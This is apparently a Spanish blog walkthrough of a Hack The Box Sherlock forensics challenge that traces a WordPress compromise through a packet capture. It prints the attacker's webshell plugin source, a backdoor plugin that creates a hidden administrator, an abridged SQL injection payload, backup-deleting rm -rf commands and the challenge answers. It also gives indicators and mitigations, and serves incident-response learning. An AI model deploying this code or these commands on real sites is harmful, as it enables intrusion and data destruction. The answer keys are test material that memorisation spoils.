---
title: "HTB Sherlock: RouteCause"
date: 2026-12-06
draft: false
platform: "HTB Sherlock"
aliases: ["/sherlocks/htb-routecause/"]
description: "Walkthrough del HTB Sherlock RouteCause (Easy, DFIR / Network Forensics). Compromiso completo de WordPress en 20 minutos trazado a través de una captura HTTP en claro. Cadena: SQLi sin autenticación por la API batch (CVE-2026-63030 + CVE-2026-60137) → plugin webshell → admin backdoor oculto → plugin vulnerable Career Section (CVE-2026-6271) → hider en mu-plugins → destrucción de backups."
tags: ["HackTheBox", "DFIR", "Easy", "NetworkForensics", "PCAP", "WordPress", "SQLInjection", "Webshell", "Wireshark", "tshark", "CVE-2026-63030", "CVE-2026-60137", "CVE-2026-6271", "sherlocks"]
categories: ["HTB Sherlocks"]
---

{{< lead >}}
Walkthrough de **RouteCause** en Hack The Box Sherlocks. Dificultad **Easy**, categoría **DFIR / Network Forensics**. Una captura de 33.059 paquetes HTTP en claro de `medicare.com.np` (WordPress 7.0.1, proveedor de servicios sanitarios). El atacante en `176.107.185.250` encadena dos CVEs del núcleo de WordPress para obtener un admin sin autenticarse, sube un plugin webshell, planta un admin oculto, instala un plugin vulnerable como segunda vía de entrada sin login, esconde persistencia en `mu-plugins` y destruye los backups de UpdraftPlus — todo en HTTP en claro.
{{< /lead >}}

{{< badge >}}HackTheBox{{< /badge >}}
{{< badge >}}DFIR{{< /badge >}}
{{< badge >}}Easy{{< /badge >}}

---

## 🗺️ Sherlock Info

| Campo | Valor |
|-------|-------|
| **Nombre** | RouteCause |
| **Categoría** | DFIR / Network Forensics |
| **Dificultad** | Easy |
| **Evidencia** | `routecause.pcap` (33.059 paquetes, HTTP en claro) |
| **SHA256** | `90fd20ea95a3133bae7ae1ad2b50610656b9bc37502773de4ef545ab03de8cc3` |
| **Objetivo** | `medicare.com.np` (WordPress 7.0.1, proveedor sanitario) |
| **IP atacante** | `176.107.185.250` |
| **Técnicas** | Enumeración web · SQLi sin autenticación · plugin webshell · admin backdoor oculto · plugin vulnerable · persistencia en `mu-plugins` · destrucción de backups |

---

## 1. Escenario y Método

Un sitio web de salud fue comprometido y backdooreado en aproximadamente 20 minutos. Todo el tráfico es **HTTP en claro**, por lo que el ataque completo (peticiones, contraseñas, archivos subidos) es legible directamente en la captura.

```bash
sha256sum routecause.pcap
tshark -r routecause.pcap -q -z io,phs
tshark -r routecause.pcap -Y http.request -T fields \
  -e ip.src -e http.host -e http.user_agent | sort | uniq -c | sort -rn
```

El atacante usa **cuatro User-Agents distintos** — uno por fase:

| User-Agent | Peticiones | Fase |
|------------|-----------|------|
| `Mozilla/5.0 (X11; Linux x86_64; rv:140.0) … Firefox/140.0` | 436 | Actividad manual en el navegador |
| `Mozilla/5.0 (X11; U; Linux i686; en-US; rv:1.9.1.16) Gecko/20120421 Gecko Firefox/11.0` | 178 | **Herramienta de enumeración** |
| `wp2shell` | 81 | **Herramienta de explotación** |
| `WordPress/7.0.1; http://medicare.com.np/` | 1 | El propio sitio (comprobación de actualizaciones) |

> 💡 **Método:** Seguir los cambios de User-Agent — cada cambio marca una nueva herramienta y un nuevo objetivo. Todas las horas en **UTC**, fecha `2026-07-30`.

---

## 2. Reconocimiento (Tareas 1-3)

### 2.1 Tarea 1: IP del atacante

Todo el tráfico malicioso proviene de una única dirección hacia el servidor web `172.18.0.3`.

✅ **Respuesta:** `176.107.185.250`

### 2.2 Tarea 2: User-Agent de la herramienta de enumeración

A las 19:09:44 el User-Agent cambia a una cadena de Firefox 11 de 2012 — imposible en un sistema de 2026. Inmediatamente lanza cientos de peticiones a nombres predecibles como `/wp-configbak` — un escaneo por diccionario clásico.

✅ **Respuesta:** `Mozilla/5.0 (X11; U; Linux i686; en-US; rv:1.9.1.16) Gecko/20120421 Gecko Firefox/11.0`

### 2.3 Tarea 3: Inicio de la enumeración

```bash
tshark -r routecause.pcap -Y 'http.user_agent contains "rv:1.9"' \
  -T fields -e frame.time_utc -e http.request.uri | head -1
```

```
Jul 30, 2026 19:09:44.438925 UTC   GET /
```

El escaneo completo dura unos 6 segundos. Antes de las 19:09:44 el atacante solo había abierto la página de inicio con el navegador real.

✅ **Respuesta:** `2026-07-30 19:09:44` UTC

---

## 3. Explotación del Núcleo de WordPress (Tareas 4-8)

### 3.1 Tarea 4: User-Agent de la herramienta de explotación

A las 19:11:01, justo después del escaneo, aparece un nuevo User-Agent. La herramienta se anuncia a sí misma por su propio nombre.

✅ **Respuesta:** `wp2shell`

### 3.2 Tarea 5: Endpoint de la API abusado

La herramienta envía `POST /?rest_route=/batch/v1` repetidamente (18 peticiones) con JSON profundamente anidado:

```json
{"requests": [
  {"method": "POST", "path": "///"},
  {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [
     {"method": "POST", "path": "///"},
     {"method": "GET",  "path": "/wp/v2/posts/999999?author_exclude=0) UNION SELECT ..."}
  ]}}
]}
```

El endpoint batch de la API REST no requiere autenticación. Las rutas anidadas confunden su enrutamiento interno, por lo que el valor de `author_exclude` llega a la consulta SQL sin sanear — inyección SQL sin autenticación.

✅ **Respuesta:** `/wp-json/batch/v1` (accedido como `/?rest_route=/batch/v1`)

### 3.3 Tarea 6: CVEs explotados

Esta es la cadena pública de **wp2shell**. Se necesitan dos vulnerabilidades juntas:

| CVE | Descripción |
|-----|-------------|
| **CVE-2026-63030** | Confusión de rutas en el batch de la API REST — permite a un usuario anónimo alcanzar la consulta vulnerable |
| **CVE-2026-60137** | Inyección SQL en `author__not_in` (`author_exclude`) de `WP_Query` |

Afecta a WordPress 6.9.0–6.9.4 y 7.0.0–7.0.1. El sitio corre 7.0.1 (confirmado por la comprobación de actualizaciones en la captura: `WordPress/7.0.1`). Corregido en 7.0.2.

✅ **Respuesta:** `CVE-2026-63030`, `CVE-2026-60137`

### 3.4 Tarea 7: Credenciales del administrador temporal

El SQL inyectado enumera la base de datos paso a paso (versión → nombre de BD → tablas → IDs de usuario), luego inserta un nuevo admin. Las mismas credenciales aparecen de inmediato en la petición de login:

```
POST /wp-login.php
log=wp2_bb9ed300485b&pwd=Wp2%2188_r0dvCRWzTvoGK9Cbz
```

(`%21` decodifica a `!`)

✅ **Respuesta:** `wp2_bb9ed300485b` / `Wp2!88_r0dvCRWzTvoGK9Cbz`

### 3.5 Tarea 8: Archivo subido para ejecutar comandos

Con el admin temporal, la herramienta navega a `plugin-install.php?tab=upload` y sube `wp2shell_602a13ff.zip` (563 bytes). Dentro hay un único archivo PHP:

```php
/* Plugin Name: wp2shell  Description: Temporary command runner. */
if (hash_equals('371256987160f9071327d99b5eef4723', (string)($_GET['t'] ?? ''))
    && isset($_GET['c'])) {
    echo 'WP2SHELL::' . shell_exec((string)$_GET['c']) . '::END';
}
```

Un token `t` protege el acceso; el parámetro `c` se pasa directamente a `shell_exec`. Primera llamada de prueba a las 19:12:58: `…wp2shell_602a13ff.php?t=…&c=pwd`.

> 💡 La herramienta incluso tiene una opción `delete_user` para eliminar su admin temporal después — limpieza incorporada.

✅ **Respuesta:** `wp2shell_602a13ff.php`

---

## 4. Persistencia: el Plugin Backdoor (Tareas 9-11)

A las 19:14:42 el atacante toma el control manualmente en el navegador (Firefox 140), accediendo con la misma cuenta temporal. A las **19:17:34** sube un segundo plugin.

### 4.1 Tarea 9: Hash del archivo backdoor

La subida es `wp-insights-collector.zip`. Extraído del cuerpo multipart del frame 18285:

| Archivo | SHA256 |
|---------|--------|
| `wp-insights-collector.zip` (subido) | `cd00aeba368343bc0a8e612a853b2dea8c2b24e84cc7001b46ee3f1593913431` |
| `wp-insights-collector.php` (dentro) | `ae29e0acf2071277f3dbca178895f2602c4d06e42727225aa6a610803393abe4` |

Su código parece un plugin de analíticas legítimo pero oculta un disparador de creación y lógica de ocultamiento:

```php
/* Plugin Name: WP Insights Collector */

if ($_GET['collect'] == 'go') {
    if (!username_exists('wp_insights_user')) {
        $user_id = wp_create_user('wp_insights_user', 'insightsuser@!123');
        $user = new WP_User($user_id);
        $user->set_role('administrator');
    }
}
// + hooks que eliminan 'wp_insights_user' de la página Usuarios y de los conteos
```

✅ **Respuesta:** `cd00aeba368343bc0a8e612a853b2dea8c2b24e84cc7001b46ee3f1593913431`

> ⚠️ **Nota:** Si la plataforma rechaza el hash del ZIP, prueba el hash del PHP interno: `ae29e0acf2071277f3dbca178895f2602c4d06e42727225aa6a610803393abe4`

### 4.2 Tarea 10: Credenciales de la cuenta backdoor

✅ **Respuesta:** `wp_insights_user` / `insightsuser@!123`

### 4.3 Tarea 11: Cuándo se activó el backdoor

El plugin se activa a las 19:17:36. El atacante visita entonces la URL de disparo:

```
frame 19072   Jul 30, 2026 19:18:29.594220 UTC   GET /?collect=go
```

✅ **Respuesta:** `2026-07-30 19:18:29` UTC

---

## 5. Segunda Vía de Entrada: Plugin Career Section (Tareas 12-14)

### 5.1 Tarea 12: La vulnerabilidad introducida a propósito

A las 19:18:59 el atacante sube **`career-section.1.7.zip`** (un plugin real, 118 KB) y lo activa. Esta versión tiene una vulnerabilidad conocida de subida de archivos sin autenticación: su manejador de envío de CV no comprueba el tipo de archivo, por lo que cualquiera puede subir un PHP sin estar autenticado.

| CVE | Detalle |
|-----|---------|
| **CVE-2026-6271** | Career Section ≤ 1.7, subida arbitraria de archivos sin autenticación (CWE-434), CVSS 9.8. Corregido en 1.8 |

> 💡 **Hallazgo clave:** El atacante instala deliberadamente una **versión antigua y conocida como vulnerable** para mantener una puerta de entrada que sobrevive a un cambio de contraseñas e incluso a actualizaciones del núcleo de WordPress.

✅ **Respuesta:** `CVE-2026-6271`

### 5.2 Tarea 13: Página publicada para exponer el formulario de subida

El plugin añade un tipo de entrada `csection` con un formulario de solicitud público. El atacante crea y publica una entrada:

```
POST /wp-admin/post.php
post_type   = csection
post_title  = Health Care Assistant Needed
post_status = publish   (slug: health-care-assistant-needed)
```

✅ **Respuesta:** `Health Care Assistant Needed`

### 5.3 Tarea 14: Ruta final del archivo subido

A las 19:26:50 el atacante envía el formulario público y sube `hider.php` a través del campo de CV:

```
POST /?csection=health-care-assistant-needed
cv  filename="hider.php"  Content-Type: application/x-php
```

`hider.php` es un **ocultador de plugins de must-use** — elimina plugins concretos de la lista de Plugins para todos los admins excepto los especificados, mientras siguen ejecutándose. El plugin almacena las subidas con un prefijo de timestamp. El atacante usa entonces el webshell existente para moverlo:

```
19:29:51  cd /var/www/html/wp-content/uploads/cs_applicant_submission_files
          mv 1785439610_hider.php ../../mu-plugins/hider.php
```

`mu-plugins` carga automáticamente y nunca aparece en la página de administración de Plugins — el escondite ideal.

✅ **Respuesta:** `/var/www/html/wp-content/mu-plugins/hider.php`

---

## 6. Destrucción de los Backups (Tarea 15)

El atacante lista `wp-content`, encuentra la carpeta `updraft` (el plugin de backups **UpdraftPlus**) y borra las copias de seguridad. Antes de eso, la evidencia de la subida del CV también es eliminada:

```
19:31:04  rm -rf cs_applicant_submission_files
19:31:29  cd /var/www/html/wp-content/updraft ; ls
19:31:37  rm -rf backup*                        ← backups destruidos
19:31:54  rm -rf <carpeta del plugin wp2shell>  ← la herramienta se autoeliminla
```

> 💡 Sin backups, el propietario del sitio no puede restaurar una copia limpia. Eliminar el plugin `wp2shell` al final oculta el primer punto de entrada de una inspección del sistema de archivos.

✅ **Respuesta:** `2026-07-30 19:31:37` UTC

---

## 7. Línea de Tiempo Reconstruida

| Hora (UTC) | Evento |
|------------|--------|
| 19:09:44 | Comienza la enumeración por diccionario (UA Firefox 11) |
| 19:11:01 | Herramienta `wp2shell` inicia; SQLi a través de `/batch/v1` |
| 19:12:53 | Admin temporal `wp2_bb9ed300485b` inicia sesión |
| 19:12:55 | Plugin webshell `wp2shell_602a13ff.zip` subido |
| 19:14:42 | El atacante cambia a actividad manual en el navegador |
| 19:17:34 | Plugin backdoor `wp-insights-collector.zip` subido |
| 19:18:29 | `/?collect=go` crea el admin oculto `wp_insights_user` |
| 19:18:59 | `career-section 1.7` vulnerable instalado (CVE-2026-6271) |
| 19:24:43 | Página "Health Care Assistant Needed" publicada |
| 19:26:50 | `hider.php` subido mediante el formulario de CV público |
| 19:29:51 | `hider.php` movido a `mu-plugins/` |
| 19:31:04 | Carpeta de subidas eliminada |
| 19:31:37 | Backups de UpdraftPlus borrados |
| 19:31:54 | El plugin `wp2shell` se autoelimina |

---

## 8. Resumen y Lecciones Aprendidas

**Cadena de compromiso:**

1. Escaneo por diccionario, luego exploit `wp2shell` (CVE-2026-63030 + CVE-2026-60137) obtiene un admin sin autenticarse.
2. Plugin webshell (`wp2shell_602a13ff.zip`) habilita ejecución remota de comandos.
3. Plugin falso de analíticas (`WP Insights Collector`) crea un admin oculto bajo demanda.
4. Plugin antiguo vulnerable (`Career Section 1.7`, CVE-2026-6271) proporciona una vía de entrada persistente sin login.
5. `hider.php` movido a `mu-plugins/` oculta todos los plugins de la vista del administrador.
6. Backups y rastros eliminados.

**Lo que aprendí:**

- **Seguir los cambios de User-Agent.** Cada cambio de fase marca una nueva herramienta y un nuevo objetivo. Filtrar por UA en tshark da un mapa instantáneo del ataque.
- El HTTP en claro permite **extraer archivos subidos** del cuerpo de la captura y calcular sus hashes — idénticos a los que daría un artefacto del sistema de archivos.
- **`mu-plugins` es un punto ciego.** A diferencia de los plugins normales, carga en silencio automáticamente y no aparece en la página de administración. Cualquier checklist de threat hunting debe incluirlo.
- Los atacantes instalan deliberadamente **software con vulnerabilidades conocidas** para mantener una puerta trasera que sobrevive a rotaciones de credenciales e incluso a actualizaciones del núcleo.
- **Los backups off-site e inmutables** son la última línea de defensa contra atacantes destructivos.

**Indicadores de Compromiso:**

| Tipo | Valor |
|------|-------|
| IP atacante | `176.107.185.250` |
| User-Agents | `wp2shell` · Firefox/11.0 (UA de 2012) |
| Cuentas | `wp2_bb9ed300485b` · `wp_insights_user` |
| Archivos | `plugins/wp2shell_602a13ff/` · `plugins/wp-insights-collector/` · `mu-plugins/hider.php` |
| Hash (ZIP) | `cd00aeba368343bc0a8e612a853b2dea8c2b24e84cc7001b46ee3f1593913431` |
| URLs | `/?rest_route=/batch/v1` · `/?collect=go` |
| CVEs | CVE-2026-63030 · CVE-2026-60137 · CVE-2026-6271 |

**Mitigaciones:**

| Vector de ataque | Mitigación |
|------------------|------------|
| Vulnerabilidades del núcleo de WordPress | Habilitar actualizaciones automáticas; actualizar a 7.0.2+ |
| Abuso anónimo de la API batch | Regla WAF bloqueando peticiones no autenticadas a `/batch/v1` con rutas anidadas |
| HTTP en claro | HTTPS en todos los entornos — contraseñas y archivos subidos no deben ir en claro |
| Subida de plugins desde el admin | `DISALLOW_FILE_MODS` en `wp-config.php`; despliegues via CI/CD, no desde la UI |
| Plugin vulnerable | Inventario de plugins; eliminar plugins no usados; alertar en instalaciones nuevas |
| PHP en carpetas de subidas | Denegar ejecución de PHP en `wp-content/uploads` a nivel de servidor |
| Punto ciego de `mu-plugins` | Monitorizar `mu-plugins` en busca de archivos inesperados; alertar en adiciones |
| Cuentas de usuario ocultas | Auditar la tabla de usuarios directamente en la base de datos, no solo desde la UI de admin |
| Backups en el mismo servidor | Mantener backups off-site, inmutables y probados; alertar ante borrado de backups |
